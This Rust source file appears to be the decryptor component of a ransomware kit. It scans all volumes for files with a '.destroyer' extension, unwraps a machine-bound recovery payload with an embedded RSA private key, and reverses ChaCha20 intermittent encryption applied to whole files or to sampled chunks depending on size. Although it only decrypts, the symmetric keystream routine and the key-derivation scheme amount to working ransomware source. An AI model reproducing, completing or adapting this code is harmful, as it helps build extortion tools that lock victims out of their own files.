mod Helper;

use chacha20::{
    cipher::{KeyIvInit, StreamCipher, StreamCipherSeek},
    ChaCha20,
};
use rsa::{
    pkcs8::DecodePrivateKey,
    Oaep, RsaPrivateKey,
};
use sha2::{Digest, Sha256};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};

include!(concat!(env!("OUT_DIR"), "/rsa_private.rs"));

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DecryptionMode {
    Full,
    PartialSmallChunks,
    PartialLargeChunks,
}

impl DecryptionMode {
    fn get(size_bytes: u64) -> Self {
        let mb = size_bytes / (1024 * 1024);
        match mb {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Rebuilder {
    private_key: &'static str,
    nonce: [u8; 12],
    machine_identifier: String,
    gen_file_extension: String,
}

impl Rebuilder {
    fn new(private_key: &'static str, gen_file_extension: String) -> Result<Self, Box<dyn std::error::Error>> {
        let fallback = Helper::files_io::fallback_file().ok_or("Could not determine the fallback recovery file")?;
        let wrapped = std::fs::read(&fallback).map_err(|e| {format!("Could not read recovery payload at {}: {e}", fallback.display())})?;
        let private_key = RsaPrivateKey::from_pkcs8_pem(private_key).map_err(|_| "Invalid RSA private key")?;
        let plaintext = private_key.decrypt(Oaep::new::<Sha256>(), &wrapped).map_err(|_| "RSA-OAEP recovery payload decryption failed")?;
        let payload = String::from_utf8(plaintext)?;
        let (machine_identifier, nonce_hex) = payload.split_once(':').ok_or("Malformed recovery payload")?;
        let nonce_bytes = hex::decode(nonce_hex)?;
        if nonce_bytes.len() != 12 {
            return Err("Recovery payload contains an invalid 12-byte nonce".into());
        }
        let mut nonce = [0u8; 12];
        nonce.copy_from_slice(&nonce_bytes);

        Ok(Self {
            private_key: rsa_private_key(),
            nonce,
            machine_identifier: machine_identifier.to_string(),
            gen_file_extension,
        })
    }

    fn derive_file_key(&self, file: &Path, nonce: &[u8; 12]) -> [u8; 32] {
        let suffix = format!(".{}", self.gen_file_extension.trim_start_matches('.'));
        let path_str = file.to_string_lossy();
        let canonical = path_str
            .strip_suffix(&suffix)
            .unwrap_or(&path_str)
            .to_lowercase();

        let mut hasher = Sha256::new();
        hasher.update(self.machine_identifier.as_bytes());
        hasher.update(nonce);
        hasher.update(canonical.as_bytes());
        let out = hasher.finalize();
        let mut key = [0u8; 32];
        key.copy_from_slice(&out);
        key
    }

    fn decrypt_file(&self, file: &Path) -> Result<(), Box<dyn std::error::Error>> {
        let file_size = Helper::files_io::file_size(file);
        let mut mode = DecryptionMode::get(file_size);

        let suffix = format!(".{}", self.gen_file_extension.trim_start_matches('.'));
        let original_path = file
            .to_string_lossy()
            .strip_suffix(&suffix)
            .map(PathBuf::from)
            .unwrap_or_else(|| file.to_path_buf());

        if let Some(original_extension) = original_path
            .extension()
            .and_then(|extension| extension.to_str())
        {
            let original_extension = format!(".{}", original_extension.to_lowercase());
            if [".txt", ".log", ".csv"].contains(&original_extension.as_str()) {
                mode = DecryptionMode::Full;
            }
        }

        let key = self.derive_file_key(file, &self.nonce);
        Self::apply_decryption(file, &key, &self.nonce, file_size, &mode)?;

        if original_path.exists() {
            return Err(format!("Refusing to overwrite existing file: {}", original_path.display()).into());
        }
        std::fs::rename(file, &original_path)?;
        Ok(())
    }

    fn run(&self) -> Result<(), Box<dyn std::error::Error>> {
        let mut recovered = 0usize;
        let mut failed = 0usize;

        for root in Helper::finder::collect_roots() {
            for file in Helper::finder::walk_volume(&root, vec!["*.destroyer".to_string()]) {
                if !file.is_file() {
                    continue;
                }
                match self.decrypt_file(&file) {
                    Ok(()) => recovered += 1,
                    Err(error) => {
                        eprintln!("{}: {error}", file.display());
                        failed += 1;
                    }
                }
            }
        }

        println!("Recovered {recovered} file(s); {failed} failed or skipped.");
        Ok(())
    }

    fn apply_decryption(
        file: &Path,
        key: &[u8; 32],
        nonce: &[u8; 12],
        file_size: u64,
        mode: &DecryptionMode,
    ) -> Result<(), std::io::Error> {
        let mut f = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .open(file)?;

        let chunks: Vec<(u64, usize)> = match mode {
            DecryptionMode::Full => vec![(0, file_size as usize)],
            DecryptionMode::PartialSmallChunks => {
                let cs = 32 * 1024u64;
                vec![
                    (0, cs.min(file_size) as usize),
                    ((file_size / 4).min(file_size.saturating_sub(cs)), cs.min(file_size) as usize),
                    ((file_size / 2).min(file_size.saturating_sub(cs)), cs.min(file_size) as usize),
                ]
            }
            DecryptionMode::PartialLargeChunks => {
                let cs = 64 * 1024u64;
                let mut chunks = Vec::with_capacity(5);
                for pct in [0u64, 20, 40, 60, 80] {
                    let offset = (file_size * pct / 100).min(file_size.saturating_sub(cs));
                    chunks.push((offset, cs.min(file_size) as usize));
                }
                chunks
            }
        };

        let mut cipher = ChaCha20::new(key.into(), nonce.into());
        let mut buffer = vec![0u8; 64 * 1024];

        for (offset, len) in chunks {
            if len == 0 || offset >= file_size {
                continue;
            }
            let len = len.min((file_size - offset) as usize);
            if len == 0 {
                continue;
            }

            f.seek(SeekFrom::Start(offset))?;
            f.read_exact(&mut buffer[..len])?;
            cipher.seek(offset);
            cipher.apply_keystream(&mut buffer[..len]);
            f.seek(SeekFrom::Start(offset))?;
            f.write_all(&buffer[..len])?;
        }

        f.flush()?;
        Ok(())
    }
}

fn main() {
    let private_key = rsa_private_key();
    match Rebuilder::new(private_key, ".destroyer".to_string()) {
        Ok(rebuilder) => {
            if let Err(error) = rebuilder.run() {
                std::process::exit(1);
            }
        }
        Err(error) => {
            std::process::exit(1);
        }
    }
}
